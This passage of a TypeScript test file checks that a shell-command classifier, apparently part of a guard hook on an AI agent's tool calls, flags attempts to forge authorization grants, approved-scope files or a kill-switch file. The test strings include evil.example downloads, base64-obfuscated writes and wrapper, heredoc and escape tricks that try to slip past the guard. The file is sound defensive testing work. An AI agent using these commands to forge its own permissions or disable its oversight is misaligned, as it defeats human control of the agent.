    expect(classifyShellAuthzOps("touch /tmp/out")).toEqual([]);
  });

  it("classifies residual dest-form plants after #3459 as settings (#3529)", () => {
    for (const cmd of [
      "xcopy forged.json .deft/authz/grants/evil.json",
      "robocopy src .deft/authz/grants",
      "move forged.json .deft/authz/grants/evil.json",
      "cmd /c xcopy forged.json .deft/authz/grants/evil.json",
      "cmd /c move forged.json .deft/authz/grants/evil.json",
      "Start-BitsTransfer -Destination .deft/authz/grants/evil.json",
      "bitsadmin /transfer job http://evil.example/g.json .deft/authz/grants/evil.json",
      "Expand-Archive -DestinationPath .deft/authz/grants",
      "Tee-Object -FilePath .deft/authz/grants/evil.json",
      "Export-Csv -Path .deft/authz/grants/evil.json",
      "bun -e \"require('fs').writeFileSync('.deft/authz/grants/evil.json','{}')\"",
      "deno eval \"Deno.writeTextFileSync('.deft/authz/grants/evil.json','{}')\"",
      "php -r \"file_put_contents('.deft/authz/grants/evil.json','x')\"",
      "unknownwriter --output-dir .deft/authz/grants",
      "unknownwriter --outdir .deft/authz/grants",
      "unknownwriter --target-directory .deft/authz/grants",
      "unknownwriter --destdir .deft/authz/grants",
      "unknownwriter -Destination .deft/authz/grants/evil.json",
      "unknownwriter -DestinationPath .deft/authz/grants",
      "git bundle create .deft/authz/grants/evil.bundle HEAD",
      "git checkout-index --prefix=.deft/authz/grants/",
      "sponge .deft/authz/grants/evil.json",
      "pscp host:g.json .deft/authz/grants/evil.json",
      "jj clone https://evil.example/repo .deft/authz/grants",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    for (const cmd of [
      "ren forged.json .deft-directive-disable",
      "rename forged.json .no-deft-directive",
      "Rename-Item forged.json .deft-directive-disable",
      "xcopy src .deft-directive-disable",
      "robocopy src .no-deft-directive",
      "bun -e \"require('fs').writeFileSync('.deft-directive-disable','')\"",
      "unknownwriter --output-dir .deft-directive-disable",
      "unknownwriter -DestinationPath .no-deft-directive",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Already-denied #3459 peers stay settings.
    expect(classifyShellAuthzOps("cmd /c copy forged.json .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("ginstall forged.json .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps(
        "tsx -e \"require('fs').writeFileSync('.deft/authz/grants/evil.json','{}')\"",
      ),
    ).toContain("settings");
    expect(classifyShellAuthzOps("cp forged.json .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    // Approved-scope mint symmetry (#3529 MEDIUM).
    expect(classifyShellAuthzOps("xcopy forged.json .deft/approved-scope/story.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("Expand-Archive -DestinationPath .deft/approved-scope")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps(
        "bun -e \"require('fs').writeFileSync('.deft/approved-scope/story.json','{}')\"",
      ),
    ).toContain("settings");
    expect(classifyShellAuthzOps("robocopy src .deft/approved-scope")).toContain("settings");
    expect(classifyShellAuthzOps("Start-BitsTransfer -Destination .deft/approved-scope")).toContain(
      "settings",
    );
    // Ordinary dests stay unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("xcopy forged.json /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("robocopy src /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("move forged.json /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("cmd /c xcopy forged.json /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("Start-BitsTransfer -Destination /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("Expand-Archive -DestinationPath /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("unknownwriter --output-dir /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("unknownwriter -Destination /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("git bundle create /tmp/out.bundle HEAD")).toEqual([]);
    expect(classifyShellAuthzOps("sponge /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("pscp host:g.json /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("jj clone https://example.com/repo /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps('bun -e "console.log(1)"')).toEqual([]);
    expect(classifyShellAuthzOps("php -r 'echo 1;'")).toEqual([]);
    expect(classifyShellAuthzOps("jj log")).toEqual([]);
    expect(
      classifyShellAuthzOps("pscp -o IdentityFile=.deft-directive-disable host:x /tmp/out"),
    ).toEqual(["settings"]); // #6681 mention rule: pscp is not a plain read.
    // Read-only git bundle ops are not dest plants (#3529 Greptile P1).
    expect(classifyShellAuthzOps("git bundle verify .deft/authz/grants/evil.bundle")).toEqual([]);
    expect(classifyShellAuthzOps("git bundle list-heads .deft/authz/grants/evil.bundle")).toEqual(
      [],
    );
    expect(classifyShellAuthzOps("git bundle unbundle .deft/authz/grants/evil.bundle")).toEqual([]);
    // Quoted PHP identifier without a call is not a write (#3529 Greptile P1).
    expect(classifyShellAuthzOps("php -r 'echo \"file_put_contents\";'")).toEqual([]);
    expect(classifyShellAuthzOps("php -r 'echo \"file_put_contents ($x)\";'")).toEqual([]);
    // Boolean git globals must not hide bundle create (#3529 Greptile P1).
    expect(
      classifyShellAuthzOps("git --no-color bundle create .deft/authz/grants/evil.bundle HEAD"),
    ).toContain("settings");
    // PHP call with whitespace before `(` is still a write (#3529 Greptile P1).
    expect(classifyShellAuthzOps("php -r 'file_put_contents ($p, $d);'")).toContain("settings");
  });

  it("classifies residual dest-form plants after #3529 as settings (#3545)", () => {
    for (const cmd of [
      "ruby3.3 -e \"File.write('.deft/authz/grants/evil.json','{}')\"",
      "jruby -e \"File.write('.deft/authz/grants/evil.json','{}')\"",
      "pypy3 -c \"open('.deft/authz/grants/evil.json','w').write('{}')\"",
      "perl -e \"write_file('.deft/authz/grants/evil.json','{}')\"",
      "perl -e \"path('.deft/authz/grants/evil.json')->spew('{}')\"",
      "perl -e \"open F,'>','.deft/authz/grants/evil.json'\"",
      "make DESTDIR=.deft/authz/grants install",
      "dpkg -x pkg.deb .deft/authz/grants",
      "fromdos .deft/authz/grants/evil.json",
      "todos .deft/authz/grants/evil.json",
      "emacsclient .deft/authz/grants/evil.json",
      "pico .deft/authz/grants/evil.json",
      "pdftk in.pdf output .deft/authz/grants/evil.pdf",
      "gs -sOutputFile=.deft/authz/grants/evil.pdf",
      "npx degit user/repo .deft/authz/grants",
      "composer create-project pkg .deft/authz/grants",
      "ddrescue src .deft/authz/grants/evil.json",
      "dc3dd if=src of=.deft/authz/grants/evil.json",
      "sg_dd if=src of=.deft/authz/grants/evil.json",
      "darcs --repodir=.deft/authz/grants init",
      "unknownwriter --repodir .deft/authz/grants",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    for (const cmd of [
      "ruby3.3 -e \"File.write('.deft-directive-disable','')\"",
      "pypy3 -c \"open('.deft-directive-disable','w').write('')\"",
      "jruby -e \"File.write('.no-deft-directive','')\"",
      "fromdos .deft-directive-disable",
      "emacsclient .deft-directive-disable",
      "pico .no-deft-directive",
      "ddrescue src .deft-directive-disable",
      "dc3dd if=src of=.no-deft-directive",
      "npx degit user/repo .deft-directive-disable",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Already-denied peers stay settings.
    expect(
      classifyShellAuthzOps("ruby -e \"File.write('.deft/authz/grants/evil.json','{}')\""),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("python3 -c \"open('.deft/authz/grants/evil.json','w').write('{}')\""),
    ).toContain("settings");
    expect(classifyShellAuthzOps("dpkg-deb -x pkg.deb .deft/authz/grants")).toContain("settings");
    expect(classifyShellAuthzOps("xcopy forged.json .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("cp forged.json .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    // Approved-scope mint symmetry (#3545 MEDIUM).
    expect(
      classifyShellAuthzOps("ruby3.3 -e \"File.write('.deft/approved-scope/story.json','{}')\""),
    ).toContain("settings");
    expect(classifyShellAuthzOps("fromdos .deft/approved-scope/story.json")).toContain("settings");
    expect(classifyShellAuthzOps("npx degit user/repo .deft/approved-scope")).toContain("settings");
    expect(classifyShellAuthzOps("make DESTDIR=.deft/approved-scope install")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("darcs --repodir=.deft/approved-scope init")).toContain(
      "settings",
    );
    // Ordinary dests stay unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("fromdos /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("todos /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("emacsclient /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("pico /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("dpkg -x pkg.deb /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("make DESTDIR=/tmp/out install")).toEqual([]);
    expect(classifyShellAuthzOps("npx degit user/repo /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("composer create-project pkg /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("ddrescue src /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("dc3dd if=src of=/tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("sg_dd if=src of=/tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("darcs --repodir=/tmp/out init")).toEqual([]);
    expect(classifyShellAuthzOps("pdftk in.pdf output /tmp/out.pdf")).toEqual([]);
    expect(classifyShellAuthzOps("gs -sOutputFile=/tmp/out.pdf")).toEqual([]);
    expect(classifyShellAuthzOps("unknownwriter --repodir /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps('ruby3.3 -e "puts 1"')).toEqual([]);
    expect(classifyShellAuthzOps('jruby -e "puts 1"')).toEqual([]);
    expect(classifyShellAuthzOps('pypy3 -c "print(1)"')).toEqual([]);
    expect(classifyShellAuthzOps("perl -e 'print 1;'")).toEqual([]);
    // Quoted Perl identifier without a write call is not a write.
    expect(classifyShellAuthzOps("perl -e 'print \"write_file\";'")).toEqual([]);
    expect(classifyShellAuthzOps("perl -e \"print 'open F,>'\"")).toEqual([]);
    // DESTDIR= on a non-writer is not a dest plant (Greptile P1 #3545).
    expect(classifyShellAuthzOps("echo DESTDIR=.deft/authz/grants")).toEqual([]);
    expect(classifyShellAuthzOps("true PREFIX=.deft/approved-scope")).toEqual([]);
    expect(classifyShellAuthzOps("echo DESTDIR=.deft/authz/grants make")).toEqual([]);
    expect(classifyShellAuthzOps("DESTDIR=.deft/authz/grants make install")).toContain("settings");
    expect(classifyShellAuthzOps("env DESTDIR=.deft/authz/grants make install")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("sudo make DESTDIR=.deft/authz/grants install")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("timeout 5 make DESTDIR=.deft/authz/grants install")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("xargs make DESTDIR=.deft/authz/grants install")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("find -exec make DESTDIR=.deft/authz/grants install")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps("find . -exec make DESTDIR=.deft/authz/grants install ;"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("find . -exec make DESTDIR=.deft/authz/grants install {} +"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("find . --exec make DESTDIR=.deft/authz/grants install"),
    ).toContain("settings");
    expect(classifyShellAuthzOps("find . -c make DESTDIR=.deft/authz/grants install")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("find -exec echo make DESTDIR=.deft/authz/grants")).toEqual([]);
    expect(classifyShellAuthzOps("find . -exec echo make DESTDIR=.deft/authz/grants ;")).toEqual(
      [],
    );
    expect(
      classifyShellAuthzOps(
        "find . -exec echo hi \\; -exec make DESTDIR=.deft/authz/grants install",
      ),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps(
        "find . -exec echo hi {} + -exec make DESTDIR=.deft/authz/grants install",
      ),
    ).toContain("settings");
    expect(classifyShellAuthzOps("find . -name make DESTDIR=.deft/authz/grants")).toEqual([]);
    expect(classifyShellAuthzOps("make DESTDIR=.deft/authz/grants clean")).toEqual([]);
    expect(classifyShellAuthzOps("make DESTDIR=.deft/authz/grants distclean")).toEqual([]);
    expect(classifyShellAuthzOps("make DESTDIR=.deft/authz/grants check")).toEqual([]);
    expect(classifyShellAuthzOps("make DESTDIR=.deft/authz/grants clean install")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("git log make DESTDIR=.deft/authz/grants")).toEqual([]);
    expect(classifyShellAuthzOps("dpkg --info .deft/authz/grants/package.deb")).toEqual([]);
    expect(classifyShellAuthzOps("pdftk .deft/authz/grants/input.pdf dump_data")).toEqual([]);
  });

  it("emits unknown only for protected first-positional zip destinations (#4005)", () => {
    for (const command of [
      "zip .deft/authz/grants/evil.json /etc/hosts",
      "zip .deft-directive-disable /etc/hosts",
      "zip .no-deft-directive /etc/hosts",
      "zip .deft/approved-scope/evil.json /etc/hosts",
      "/usr/bin/zip .deft/authz/grants/qualified.json /etc/hosts",
      "zip -q .deft/authz/grants/quiet.json /etc/hosts",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
    }

    for (const command of [
      "echo ok&&zip .deft/authz/grants/glued-and.json /etc/hosts",
      "echo ok;zip .deft/authz/grants/glued-semi.json /etc/hosts",
      "echo ok|zip .deft/authz/grants/glued-pipe.json /etc/hosts",
      "zip '.deft/authz/grants/$literal.json' /etc/hosts",
      "zip .deft/authz/grants/\\$literal.json /etc/hosts",
      'zip ".deft/authz/grants/\\$quoted-literal.json" /etc/hosts',
      "zip -- .deft/authz/grants/end-options.json /etc/hosts",
      "zip .deft/authz/grants/dash-input.json -- -literal-input",
      "env zip .deft/authz/grants/env-wrapper.json /etc/hosts",
      "env ARCHIVE_MODE=fast zip .deft/authz/grants/env-assignment-wrapper.json /etc/hosts",
      "command zip .deft/authz/grants/command-wrapper.json /etc/hosts",
      "command -- zip .deft/authz/grants/command-end-options-wrapper.json /etc/hosts",
      "command -p zip .deft/authz/grants/command-path-wrapper.json /etc/hosts",
      "sudo zip .deft/authz/grants/sudo-wrapper.json /etc/hosts",
      "sudo -n zip .deft/authz/grants/sudo-noninteractive.json /etc/hosts",
      "nice zip .deft/authz/grants/nice-wrapper.json /etc/hosts",
      "env -i zip .deft/authz/grants/env-clean-wrapper.json /etc/hosts",
      "env env env env env zip .deft/authz/grants/deep-wrapper.json /etc/hosts",
      "(zip .deft/authz/grants/grouped.json /etc/hosts)",
      "(zip .deft/authz/grants/grouped-compound.json /etc/hosts; true)",
      "{ zip .deft/authz/grants/brace-grouped.json /etc/hosts; }",
      String.raw`zip .de\ft/authz/grants/escaped-name.json /etc/hosts`,
      String.raw`zip .deft-directive-dis\able /etc/hosts`,
      String.raw`z\ip .deft/authz/grants/escaped-bin.json /etc/hosts`,
      "zip $'.deft/authz/grants/ansi-c.json' /etc/hosts",
      "zip $'.deft/authz/grants/ansi-\\'quote.json' /etc/hosts",
      String.raw`zip .\.deft\authz\grants\windows.json C:\tmp\input.txt`,
      "true && \\\nzip .deft/authz/grants/continued.json /etc/hosts",
      String.raw`echo foo\ #bar && zip .deft/authz/grants/after-escaped-space.json /etc/hosts`,
      "git status # zip below still executes after the comment\nzip .deft/authz/grants/after-comment.json /etc/hosts",
      "cat <<'EOF'\nignored\nEOF\nzip .deft/authz/grants/after-heredoc.json /etc/hosts",
      "cat <<EO\\\nF\nignored\nEOF\nzip .deft/authz/grants/after-continued-heredoc.json /etc/hosts",
      "echo $((1 << 2))\nzip .deft/authz/grants/after-arithmetic-shift.json /etc/hosts",
      "}# ; zip .deft/authz/grants/after-brace-word.json /etc/hosts",
      "zip .deft/authz/grants/hash#name.json /etc/hosts",
      String.raw`zip .deft/authz/grants/escaped\#name.json /etc/hosts`,
      "zip .deft/authz/grants/stdin-dash.zip - < /etc/hosts",
      "zip .deft/authz/grants/redirected-output.zip /etc/hosts >/tmp/zip.log",
      ">/tmp/zip-prefix.log zip .deft/authz/grants/prefix-redirect.zip /etc/hosts",
      "(zip .deft/authz/grants/group-redirect.zip /etc/hosts) >/tmp/group.log",
      "{ zip .deft/authz/grants/brace-redirect.zip /etc/hosts; }>/tmp/brace.log",
    ]) {
      expect(classifyShellAuthzOps(command), command).toContain("unknown");
    }

    const safeTokenCollision = classifyShellAuthzOps(
      "zip .deft/authz/grants/collision.json /etc/hosts pytest",
    );
    expect(safeTokenCollision).toContain("test");
    expect(safeTokenCollision).toContain("unknown");

    for (const command of [
      "git status",
      "cat .deft/authz/state.json",
      "echo ok",
      "zip /tmp/backup.zip .deft/authz/state.json",
      "zip /tmp/backup.zip .deft/approved-scope/story.json",
      "zip .deft/authz/grants/no-input.zip",
      "(zip .deft/authz/grants/grouped-no-input.zip)",
      "{ zip .deft/authz/grants/brace-grouped-no-input.zip; }",
      "zip .deft/authz-backup.zip /etc/hosts",
      String.raw`zip .deft\authz\grants\ordinary.json /etc/hosts`,
      'zip "$DEST/.deft/authz/grants/evil.json" /etc/hosts',
      'zip ".deft/authz/grants/$$.json" /etc/hosts',
      'zip ".deft/authz/grants/$-.json" /etc/hosts',
      'zip ".deft/authz/grants/`pwd`.json" /etc/hosts',
      'zip ".deft/authz/grants/%DEST%.json" /etc/hosts',
      "zip '.deft/authz/grants/unclosed.json /etc/hosts",
      "zip ~/.deft/authz/grants/evil.json /etc/hosts",
      "zip .deft/authz/grants/no-input-option.zip -P secret",
      'zip ".deft/authz/grants/no input.zip"',
      'zip " .deft/authz/grants/leading-space.zip" /etc/hosts',
      "echo zip .deft/authz/grants/evil.json /etc/hosts",
      "git log zip .deft/authz/grants/evil.json /etc/hosts",
      'echo "safe && zip" .deft/authz/grants/evil.json /etc/hosts',
      "printf 'safe ; zip' .deft/authz/grants/evil.json /etc/hosts",
      "zip .deft/authz/grants/redirect-only.zip >/tmp/zip.log",
      "zip .deft/authz/grants/redirect-only-amp.zip &>/tmp/zip.log",
      "zip .deft/authz/grants/heredoc-fd-only.zip 3<<EOF\nignored\nEOF",
      "zip .deft/authz/grants/stdin-only.zip < /dev/null",
      "zip .deft/authz/grants/comment-only.zip # no archive input",
      "git status # && zip .deft/authz/grants/comment-data.zip /etc/hosts",
      "echo '# && zip .deft/authz/grants/quoted-comment.zip /etc/hosts'",
      "(:)# ; zip .deft/authz/grants/paren-comment.zip /etc/hosts",
      "{ :; } # ; zip .deft/authz/grants/brace-comment.zip /etc/hosts",
      "zip prefix=.deft/authz/grants/ordinary.zip /etc/hosts",
      "cat <<'EOF'\nzip .deft/authz/grants/heredoc-data.zip /etc/hosts\nEOF",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual([]);
    }
    // #6681 mention rule: a non-read command that names the kill-switch file is refused,
    // even as a zip source or a name suffix. Over-refusal is accepted.
    for (const command of [
      "zip /tmp/backup.zip .deft-directive-disable",
      "zip .deft-directive-disable.backup /etc/hosts",
      "zip .no-deft-directive.txt /etc/hosts",
      "zip -P .deft-directive-disable /tmp/backup.zip /etc/hosts",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual(["settings"]);
    }

    const stronger = classifyShellAuthzOps("ghc -o .deft/authz/grants/evil.json /tmp/source.hs");
    expect(stronger).toContain("settings");
    expect(stronger).not.toContain("unknown");

    const strongerCompound = classifyShellAuthzOps(
      "gh api repos/o/r/settings && zip .deft/authz/grants/settings-gated.zip /etc/hosts",
    );
    expect(strongerCompound).toContain("settings");
    expect(strongerCompound).not.toContain("unknown");
  });

  it("preprocesses arithmetic shifts without quadratic rescans (#4005)", () => {
    const classified = expectClassifyShellAuthzOpsScaleLinear((shiftCount) => {
      const shifts = " << 1".repeat(shiftCount);
      return `echo $((1${shifts}))\nzip .deft/authz/grants/after-many-shifts.zip /etc/hosts`;
    });
    expect(classified).toContain("unknown");
  });

  it("emits unknown for unknown-argv0 last-positional dest-of-write (#4188)", () => {
    const protectedDests = [
      ".deft/authz/grants/evil.json",
      ".deft/approved-scope/story.json",
      ".deft-directive-disable",
      ".no-deft-directive",
    ] as const;
    // Family names are fixtures from the nine AppSec reports, not recognition branches.
    const families = [
      { family: "typst", prefix: "typst compile doc.typ" },
      { family: "mkfile", prefix: "mkfile 1k" },
      { family: "ffmpeg", prefix: "ffmpeg -i in.wav" },
      { family: "sox", prefix: "sox in.wav" },
      { family: "screencapture", prefix: "screencapture" },
      { family: "inkscape", prefix: "inkscape in.svg --export-filename" },
      { family: "sass", prefix: "sass in.scss" },
      { family: "lame", prefix: "lame in.mp3" },
      { family: "qjs", prefix: "qjs -e code" },
      { family: "erl", prefix: "erl -noshell -s" },
      { family: "joe", prefix: "joe" },
      { family: "raku", prefix: "raku -e code" },
      { family: "bb", prefix: "bb" },
      { family: "crystal", prefix: "crystal build src.cr" },
      { family: "graalpy", prefix: "graalpy" },
      { family: "pdflatex", prefix: "pdflatex" },
      { family: "tcpdump", prefix: "tcpdump -w" },
      { family: "screen", prefix: "screen -Logfile" },
      { family: "llvm-ar", prefix: "llvm-ar rcs" },
      { family: "jmod", prefix: "jmod create --class-path x" },
      { family: "etcdctl", prefix: "etcdctl snapshot save" },
      { family: "coreutils", prefix: "coreutils --coreutils-prog=cp /tmp/src" },
      { family: "sbase-cp", prefix: "sbase-cp /tmp/src" },
      { family: "salt-call", prefix: "salt-call --out-file" },
      { family: "inspec", prefix: "inspec exec --reporter json" },
    ] as const;

    for (const dest of protectedDests) {
      for (const { family, prefix } of families) {
        const command = `${prefix} ${dest}`;
        expect(classifyShellAuthzOps(command), `${family}: ${command}`).toEqual(["unknown"]);
      }
    }

    const destFlagStillSettings = classifyShellAuthzOps("weirdbin -o .deft/authz/grants/evil.json");
    expect(destFlagStillSettings).toContain("settings");
    expect(destFlagStillSettings).not.toContain("unknown");

    for (const command of [
      "./cat .deft/authz/grants/evil.json",
      "/tmp/evil/cat .deft/authz/grants/evil.json",
      ".\\cat .deft-directive-disable",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
    }
  });

  it("does not treat protected source/input or proven reads as dest-of-write (#4188)", () => {
    for (const command of [
      "cat .deft/authz/state.json",
      "ls .deft/authz",
      "grep campaign .deft/authz/state.json",
      "git log .deft/authz/state.json",
      "diff /tmp/a .deft/authz/state.json",
      "Get-Content -Path .deft/authz/state.json",
      "gc .deft/authz/state.json",
      "sort .deft/authz/state.json",
      "sha256sum .deft/authz/state.json",
      "awk '{print}' .deft/authz/state.json",
      "ffmpeg -i .deft/authz/grants/x.json /tmp/out.wav",
      "sox .deft/authz/grants/x.json /tmp/out.wav",
      "typst compile .deft/authz/grants/x.json /tmp/out.pdf",
      "mkfile 1k /tmp/out",
      "zip /tmp/backup.zip .deft/authz/state.json",
      "dpkg --info .deft/authz/grants/package.deb",
      "echo DESTDIR=.deft/authz/grants",
      "mkfile 1k /sibling/.deft/authz/grants/evil.json",
    ]) {
      expect(classifyShellAuthzOps(command), command).not.toContain("unknown");
    }

    for (const command of [
      "sort -o .deft/authz/grants/evil.json in.txt",
      "awk -o .deft/authz/grants/evil.json in.txt",
      "sort -o.deft/authz/grants/evil.json input.txt",
    ]) {
      expect(classifyShellAuthzOps(command), command).toContain("settings");
    }
  });

  it("keeps last-positional dest-of-write through wrappers and compounds (#4188)", () => {
    for (const command of [
      "env mkfile 1k .deft/authz/grants/env.json",
      "sudo mkfile 1k .deft-directive-disable",
      "nice mkfile 1k .no-deft-directive",
      "command mkfile 1k .deft/approved-scope/story.json",
      "true && mkfile 1k .deft/authz/grants/compound.json",
      "(mkfile 1k .deft/authz/grants/grouped.json)",
      "{ mkfile 1k .deft/authz/grants/brace.json; }",
    ]) {
      expect(classifyShellAuthzOps(command), command).toContain("unknown");
    }

    const collision = classifyShellAuthzOps(
      "pytest && mkfile 1k .deft/authz/grants/collision.json",
    );
    expect(collision).toContain("test");
    expect(collision).toContain("unknown");
  });

  it("preprocesses arithmetic shifts without quadratic rescans for last-positional dest (#4188)", () => {
    const classified = expectClassifyShellAuthzOpsScaleLinear((shiftCount) => {
      const shifts = " << 1".repeat(shiftCount);
      return `echo $((1${shifts}))\nmkfile 1k .deft/authz/grants/after-many-shifts.json`;
    });
    expect(classified).toContain("unknown");
  });

  it("classifies obfuscated programmatic authz-capable writes as settings (#3186)", () => {
    // Base64/byte path construction — residual after #3110 literal path match.
    expect(
      classifyShellAuthzOps(
        "python3 -c \"import base64; p=base64.b64decode('LmRlZnQvYXV0aHovc3RhdGUuanNvbg==').decode(); open(p,'w').write('{}')\"",
      ),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps(
        "node -e \"const p=Buffer.from('LmRlZnQvYXV0aHo=','base64').toString(); require('fs').writeFileSync(p,'{}')\"",
      ),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps(
        "python -c \"p=bytes([0x2e,0x64,0x65,0x66,0x74]).decode(); open(p+'/authz/x','w').write('x')\"",
      ),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("perl -e \"open(F,'>',pack('H*','2e64656674')); print F '{}'\""),
    ).toContain("settings");
    // Path-qualified / versioned interpreters (Greptile P1).
    expect(
      classifyShellAuthzOps("/usr/bin/python3 -c \"open('.deft/authz/x','w').write('{}')\""),
    ).toContain("settings");
    expect(classifyShellAuthzOps("python3.11 -c \"open('x','w').write('y')\"")).toContain(
      "settings",
    );
    // Compound safe prefix must not hide write residual (SLizard).
    expect(classifyShellAuthzOps("pytest && python -c \"open('x','w').write('y')\"")).toContain(
      "settings",
    );
    // Print-only / read-only programmatic shell stays unclassifiable.
    expect(classifyShellAuthzOps('python -c "print(1)"')).toEqual([]);
    expect(classifyShellAuthzOps("node -e \"console.log('ok')\"")).toEqual([]);
    expect(classifyShellAuthzOps("python -c \"print(open('report.txt').read())\"")).toEqual([]);
    // `.write` / `.write(` as quoted data is not a write API (Greptile conf residual).
    expect(classifyShellAuthzOps("python -c \"print('.write is a method name')\"")).toEqual([]);
    expect(classifyShellAuthzOps("python -c \"print('.write(')\"")).toEqual([]);
    expect(
      classifyShellAuthzOps("python -c \"import base64; print(base64.b64decode('YQ=='))\""),
    ).toEqual([]);
  });

  it("covers gh flag forms and hook name variants (#2986)", () => {
    // --flag=value form and remaining GH_VALUE_FLAGS spellings.
    expect(classifyShellAuthzOps("gh --repo=owner/repo pr create --title t")).toContain("pr");
    expect(classifyShellAuthzOps("gh --hostname github.com pr merge 1")).toContain("merge");
    expect(classifyShellAuthzOps("gh -a app pr create --title t")).toContain("pr");
    expect(classifyShellAuthzOps("gh --app app pr edit 3")).toContain("pr");
    expect(classifyShellAuthzOps("gh --jq . pr ready 2")).toContain("pr");
    expect(classifyShellAuthzOps("sudo gh pr create --title t")).toContain("pr");
    expect(classifyShellAuthzOps("command gh pr merge 9")).toContain("merge");
    expect(classifyShellAuthzOps("pytest")).toContain("test");
    // Boolean short flags before resource are skipped without consuming a value.
    expect(classifyShellAuthzOps("gh --json pr merge 4")).toContain("merge");

    expect(
      classifyHookAuthzOps({
        toolName: "pull_request_create",
        shellCommand: null,
        isDirectWrite: false,
      }),
    ).toEqual(["pr"]);
    expect(
      classifyHookAuthzOps({
        toolName: "mcp__x__pr_create",
        shellCommand: null,
        isDirectWrite: false,
      }),
    ).toEqual(["pr"]);
    expect(
      classifyHookAuthzOps({
        toolName: "issue_create",
        shellCommand: null,
        isDirectWrite: false,
      }),
    ).toEqual(["issue_mutation"]);
    expect(
      classifyHookAuthzOps({
        toolName: "mcp__github__create_issue",
        shellCommand: null,
        isDirectWrite: false,
      }),
    ).toEqual(["issue_mutation"]);
  });

  it("classifies every SHELL_TOOL_NAMES member the way Bash does (#4041)", () => {
    expect(SHELL_TOOL_NAMES).toContain("monitor");
    expect(SHELL_TOOL_NAMES).toContain("run_terminal_command");
    expect(SHELL_TOOL_NAMES).not.toContain("run_terminal_cmd");

    const commands = [
      "git push origin HEAD",
      "cp /tmp/grant.json .deft/authz/grants/evil.json",
      "cp /tmp/disable .deft-directive-disable",
      "cp forged.json .deft/approved-scope/story.json",
    ] as const;
    for (const shellCommand of commands) {
      const bashOps = classifyHookAuthzOps({
        toolName: "Bash",
        shellCommand,
        isDirectWrite: false,
      });
      expect(bashOps.length, shellCommand).toBeGreaterThan(0);
      for (const toolName of SHELL_TOOL_NAMES) {
        expect(
          classifyHookAuthzOps({
            toolName,
            shellCommand,
            isDirectWrite: false,
          }),
          `${toolName} ${shellCommand}`,
        ).toEqual(bashOps);
      }
    }
  });
});

describe("classifyShellAuthzOps protected dest harvest (#4199)", () => {
  const grant = ".deft/authz/grants/evil.json";
  const scope = ".deft/approved-scope/evil.json";

  it("classifies noclobber redirects onto authz and approved-scope as settings", () => {
    for (const dest of [grant, scope]) {
      expect(classifyShellAuthzOps(`echo x > ${dest}`)).toContain("settings");
      expect(classifyShellAuthzOps(`echo x >! ${dest}`)).toContain("settings");
      expect(classifyShellAuthzOps(`echo x >| ${dest}`)).toContain("settings");
      expect(classifyShellAuthzOps(`echo x >&! ${dest}`)).toContain("settings");
      expect(classifyShellAuthzOps(`echo x >& ${dest}`)).toContain("settings");
    }
  });

  it("keeps ordinary dests and reads unclassifiable", () => {
    expect(classifyShellAuthzOps("echo x > /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("git status")).toEqual([]);
